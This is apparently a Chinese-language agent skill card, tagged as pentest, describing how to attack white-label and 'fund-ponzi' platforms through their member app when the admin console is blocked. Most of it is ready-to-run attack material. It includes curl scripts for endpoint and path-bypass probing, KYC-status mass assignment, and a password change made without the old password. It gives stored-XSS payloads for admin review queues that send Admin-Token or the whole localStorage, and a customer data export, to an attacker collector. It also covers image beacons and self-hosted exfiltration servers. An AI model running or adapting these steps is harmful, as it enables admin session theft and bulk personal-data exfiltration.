---
name: whitelabel-console-offline-pivot
aliases: ["后台进不去怎么办", "会员端写接口打后台", "审核队列存XSS", "资金盘后台绕过去"]
description: "白标/资金盘后台进不去时:会员端写面+审核队列XSS/信标横向取数。"
version: 1.0.0
license: MIT
author: hermes-curator
metadata:
  hermes:
    tags: [pentest, whitelabel, ruoyi, xss, session-harvest, fund-ponzi]
    related_skills: [ruoyi-vue-plus-admin-fullchain, xss-session-harvest, cn-member-app-api-pentest, whitelabel-user-data-bulk-extraction]
---

# 白标后台离线时的会员端横向取数

后台进不去不等于没面：会员端能注册、能写，就有办法把数据从管理员浏览器里带出来。本卡管这条横向链。

## 何时用

- 指纹：RuoYi-Vue-Plus 4.x 后端 + uni-app/H5 会员端（`/api/client/*`）；后台 `/api/login` 统一回「暂无权限」；会员端非 GET 全回「暂无可用线路」。
- 后台登录被 IP 白名单 / 自定义 RSA / GA 挡住，而会员端还能注册、还能写。
- 目标有“提交后人工审核”的业务（实名/KYC、银行卡验证、提现、任务凭证、报名申请）。

## 第 1 步：把会员端跑成方法矩阵，找出唯一可写面

- 从 bundle 正则导出全部 `/client/*` 路径，对每条跑 GET/POST/PUT/PATCH/DELETE；只看是否落线路门，不看响应语义。
- 白名单写口就是全部攻击面；实测集中在 `/client/mine/*`（`creatIdCard`、`updatePassword`、`editAddress`、`transferAmount`、`updateCustomerAvatar`、`receivePwdRedEnvelope`）。
- 路径混淆（`//`、`./`、`;`、`%2f`、`%252f`、`%00`、全角斜杠、大小写、`X-Original-URL`/`X-Rewrite-URL`/`X-Forwarded-Uri`）一律被自定义 WAF 回 `非法请求：<原路径>` 或 404 —— 见到「非法请求」即判死，别换编码回炉。
- 用多个国内出口复测同一句线路门文案；逐字节相同 ⇒ 应用层 method 门，不是地域/IP 限制，别再换代理。

## 可直接复制跑的方法矩阵

```bash
H='https://<host>'
TOK='<会员 token>'

# ── 1) 从 bundle 导出全部 /client/* 路径 ──
curl -sk "$H/" -o /tmp/idx.html
grep -oE '"/?(api/)?client/[a-zA-Z0-9_/-]+"' /tmp/idx.html | tr -d '"' | sort -u > /tmp/paths.txt
#   SPA 要到 chunk 里再挖一遍
grep -ohE '"/?(api/)?client/[a-zA-Z0-9_/-]+"' /tmp/*.js 2>/dev/null | tr -d '"' | sort -u >> /tmp/paths.txt
sort -u /tmp/paths.txt -o /tmp/paths.txt; wc -l /tmp/paths.txt

# ── 2) 方法矩阵：只看落不落线路门，不看响应语义 ──
while read -r p; do
  for m in GET POST PUT PATCH DELETE; do
    printf '%-6s %-42s ' "$m" "$p"
    curl -sk -o /dev/null -w '%{http_code}\n' -X "$m" "$H$p" \
      -H "Authorization: $TOK" -H 'Content-Type: application/json' -d '{}'
  done
done < /tmp/paths.txt | grep -v ' 404$'
#   全 404 的路径直接丢；凡不是 404 的进下一轮

# ── 3) 路径混淆七变体（见到「非法请求」即判死，别换编码回炉）──
U='/client/mine/creatIdCard'
for v in "$U" "/$U" "./$U" "$U;" "/client/mine/%2fcreatIdCard" \
         "/CLIENT/MINE/CREATIDCARD" "$U%00"; do
  printf '%-44s ' "$v"
  curl -sk -o /tmp/o -w '%{http_code} %{size_download}B ' -X PUT "$H$v" \
    -H "Authorization: $TOK" -H 'Content-Type: application/json' -d '{}'
  head -c 60 /tmp/o | tr -d '\n'; echo
done
#   头变体同样试：-H 'X-Original-URL: /client/mine/creatIdCard'
#                   -H 'X-Rewrite-URL: ...'  -H 'X-Forwarded-Uri: ...'

# ── 4) KYC status 任意赋值 → 绕过实名门 ──
curl -sk -X PUT "$H/client/mine/creatIdCard" -H "Authorization: $TOK" \
  -H 'Content-Type: application/json' -d '{"status":2}'
#   判据：withdraw / payTax / buyBankCard 的回包从「请先进行实名认证」变成业务参数错误

# ── 5) 改密 type 分派（不带旧密码字段即自改成功）──
curl -sk -X PUT "$H/client/mine/updatePassword" -H "Authorization: $TOK" \
  -H 'Content-Type: application/json' -d '{"newPassword":"<新密>","type":1}'

# ── 6) 多出口复测线路门（逐字节相同 = 应用层 method 门，不是地域/IP）──
for px in <代理A> <代理B>; do
  printf '%-24s ' "$px"
  curl -sk --proxy "$px" -o /tmp/o -w '%{http_code} %{size_download}B\n' \
    -X POST "$H/client/mine/creatIdCard" -H 'Content-Type: application/json' -d '{}'
done
#   两个出口 md5sum /tmp/o 相同 ⇒ 应用层门，停止换代理
```

## 第 2 步：写口上的三个真实原语

- **KYC 状态质量赋值**：`PUT /client/mine/creatIdCard` 的 `status` 可任意写（`status:2` 直接 200），随后 `withdraw`/`payTax`/`buyBankCard` 不再要求实名（判据：回包从「请先进行实名认证」变成业务参数错误）。它不改 `isIdentityAuthentication`，不等于后台权限。
- **改密 type 分派**：`PUT /client/mine/updatePassword` 传 `{newPassword,type}` 且不带旧密码字段即自改成功；一旦带 `oldPassword`/`password`（哪怕空串）或附加 `customerId/id/phone` 就转支付密码校验（「支付密码错误,不可修改」）⇒ 只作用会话本人，别当 ATO/IDOR 打。
- **审核队列投毒**：所有“提交后后台人工审核”的表单都是管理员必看的渲染面。字段名从前端表单对象里抄，不要猜；提交后确认 200 且新记录排在队列首位。
- **信用分闸在审核队列之前**：办卡/专项卡 `name+idCard+agreement` 契约过了仍回 `CREDIT_NOT_ENOUGH`（最低档 `requiredCredit` 常 1500）= payload **没进审核表**。别在这张表单种 XSS。改种**无分闸的写面**（客服 `submitinfo` / 留言 / 工单）。
- **姓名 CJK 闸**：前端/后端 `^[\u3400-\u9fff]{2,30}$` 直接拒 `<img>`；地址字段更长也过不了分闸。Beacon 放审核文本或客服通道，不放实名姓名。
- **KYC 202 ≠ 入库**：`POST /identity` 带 `frontImage`/`status=approved`/`userId` 回 202 pending，再 `GET` 见 `identityProfile=null`、`review.queueState=pending`。extra 字段被丢；`status=approved` mass-assign 无效。`IDENTITY_REQUIRED` 在 pending 时仍挡钱包/基金/绑卡 = 上游核验（vendor 10028 一类），不是本地开关。
- **注册分/推荐分绑过审**：`registration_credit` 配置 100，新号 `creditScore=0` 直到实名通过；下线挂满 `teamCount` 涨、ledger 不加分，直到下线 `identityApproved`。农场刷不到办卡分。

## 第 3 步：先修回传通道，再谈 payload

- **别依赖公共 webhook 服务**：国内管理员浏览器到 webhook.site 一类境外服务经常不通，0 命中会被误读成“管理员没开页面”。
- 自建 HTTPS：`certbot certonly --standalone -d <公网IP>.sslip.io`（或 nip.io），nginx 443 → 本地 collector，请求体按行 JSON 落盘，大 body 单独落文件。
- **token 在 localStorage，不在 cookie**：Vue-Admin/plus-ui 把 `Admin-Token` 存 localStorage 并放 `Authorization: Bearer`；只带 `credentials:'include'` 的 fetch 全是 401。payload 必须显式读 `localStorage['Admin-Token']||localStorage['token']` 再塞头，同时带 cookie 兜底。
- **token 键名因平台而异**：同一套模板的二次开发会改名（实测有 `movie_cra_token` 这种）。payload 里按候选清单读：`movie_cra_token` → `Admin-Token` → `token` → `Authorization`，最后 fallback `JSON.stringify(localStorage)`，一次导航把整个 localStorage 带出来，不赌单一键名。

## 第 4 步：短字段 payload 阶梯（≤255 字符）

这类字段常是 `varchar(255)`：~245 字符能存，300 字符整条被后端拒并回泛化「请求失败」（不是 WAF）。按长度投放：

- **L1 导航带 token（约 105 字符，不依赖 fetch/CORS/CSP connect-src）**：
  `<img src=x onerror="location='https://<hook>/?t='+encodeURIComponent(localStorage['Admin-Token'])">`
- **L2 带 token 拉导出（≤245）**：
  `<img src=x onerror="t=localStorage['Admin-Token']||'';fetch('/api/admin/customer/export',{credentials:'include',headers:{Authorization:'Bearer '+t}}).then(r=>r.text()).then(d=>fetch('https://<hook>/',{method:'POST',body:d}))">`
- **L3 属性逃逸**：图片 URL 字段填 `x" onerror="<code>`（不需要尖括号），与 L1/L2 分开投，覆盖不同模板的转义差异。
- 同一 payload 分别放文本字段、deviceId、图片 URL 三类上下文；每条记录只放一种，命中才能回溯到上下文。

## 第 5 步：图片信标（不依赖 JS 的确定性兜底）

- 审核队列的图片字段（证件正反面、凭证、头像）填 collector URL；collector 对图片路径返回 **1×1 GIF**（43 字节），管理员看到正常缩略图。
- 浏览器渲染即回连，`Referer` = 后台真实页面 URL，附带管理员 IP/UA ⇒ 先拿面板地址与出口 IP，再决定下一步。
- **collector 必须记 `X-Forwarded-For`**：请求经自建 nginx 反代时 `client_address` 恒为 127.0.0.1，只靠 UA/Referer 判人；把 XFF 单独落字段，才能把管理员与扫描器（Censys/zgrab/本机自测）分开。
- 与 XSS 并行部署，不要互相替代：XSS 赌转义，信标赌渲染。
- **信标命中先把面板域捞出来**：Referer 里的面板域名（如 `adminhoutai.<domain>`）往往和 API 的直连 IP/端口不是一回事，是后续 CF 绕源、vhost 枚举、CMS 发现的锚点。

## 第 5.5 步：审核面分级 —— 只有渲染 HTML 的字段才谈 XSS

同一后台的审核页对字段有两种渲染方式，必须分开判断：

- **URL 面（图片/附件字段）**：模板是 `<img src="<value>">`。value 当 URL 用，属性逃逸（`x" onerror="…`）只有在模板未转义时成立；实测 KYC 三图字段提交属性注入后管理员审核、信标只有图片 GET、无 onerror 回连 ⇒ 该字段按 URL 处理并做了转义，**别再在这类字段上反复投 XSS**，留作纯信标（证明管理员在审、拿 Referer/UA）。
- **富文本面（风采/公告/反馈 content）**：模板直接渲染 HTML（`<p><span style=…>` 原样回显就是证据）。`<img src=x onerror=…>` 与 `<svg/onload=…>` 双形态投这里，才是 XSS 赌注的正确落点。
- **审核状态会关门**：KYC/实名类提交一旦被审通过（`auth_status=3`），再次提交回「认证已经完成」⇒ 通道关闭。**payload 必须在 pending 期间投**，别等审核完再补。批量账号时先查每个号 `auth_status`，优先在 1/2（未审/待审）的号上投。
- 会员资料可写字段（头像 `avatar`、昵称）回读能确认已落库；只有 `avatar` 这类真被后台列表/详情当图片渲染的字段值得投，`nickname/real_name` 常被白名单吞掉（回「更新成功」但回读不变）。

## 判死清单（别再回炉）

- `/api/login` 对所有用户名/口令/验证码/UA/Origin/XFF/Host/tenant-id/clientid 返回同一句「暂无权限」且耗时差 <10ms ⇒ IP 白名单，密码字典无效；真登录在 `/api/auth/login`（自定义 RSA 信封，官方默认密钥对全 `Failed to decrypt request body`）。
- JWT HS256：改 `loginId` 为 `sys_user:<id>`、alg:none、品牌词/AES key/商户 secret 等候选密钥全 401 ⇒ 签名有效。
- `/api/admin/*` 只有 `customer/getList`（app_user 回 500「请求失败」，需 sys_user 上下文）与 `customer/export`（权限闸）；`/api/system/*` 对 app_user 全 403。
- 域名轮换链（`lock_domain_oss/<md5>.json`，AES 解密后 `domains[]`+`nextOssUrl`）解出的别名全部同后端，不是新环境。
- S3/OSS 桶：对象可按已知 key 公读、`list-type=2` 403；key 从业务文章/接口回显的 URL 里挖，别盲猜 UUID。
- **校验器自相矛盾 = 绑定已坏，端点判死**：报 `fields.<X>字段不能为空` 而请求里已带 X（string/dict/int/array 都试过仍同一句）⇒ 后端 struct/tag 对不上，写口不可用；不要继续枚举字段名候选（bankName/bankCode/bankId… 逐个撞），立刻换面。
- **后台副本逐个指纹，重复不算新面**：同机多端口常各挂一套（管理 API / CMS / 只读镜像），鉴权文案不同（`登陆失效,请重新登陆` vs `Scoped or authentication expired`）；CMS 副本的中间件连 `/v1/admin/login` 一起拦 ⇒ 没有独立登录口，别爆破；公开配置口（`property/list` 这类）会在每个副本重复出现，别把重复当新入口。

## 成功判据

- **审核状态位是最硬的处理信号**：被审对象（KYC/实名）`auth_status` 从 2 变 3 = 管理员真的过了一遭；信标只证明页面加载，状态位证明处理。两者时间对齐才算「审核页已渲染」，再决定下一个投递面。
- 命中必须来自非攻击者 IP，且带 `Referer`（面板 URL）或明文 token/业务 JSON；只有自己 IP 的自测不算。
- 投毒成功 ≠ 触发；报告写「已布点，待触发」，别写「已拿到管理员会话」。collector 里 Censys/zgrab/curl/本机 IP 不算运营打开。
- 交付分层：已拿到的（如投票列表实名、注册流手机号+明文密码）与未拿到的（后台全库）分开写，不粉饰。
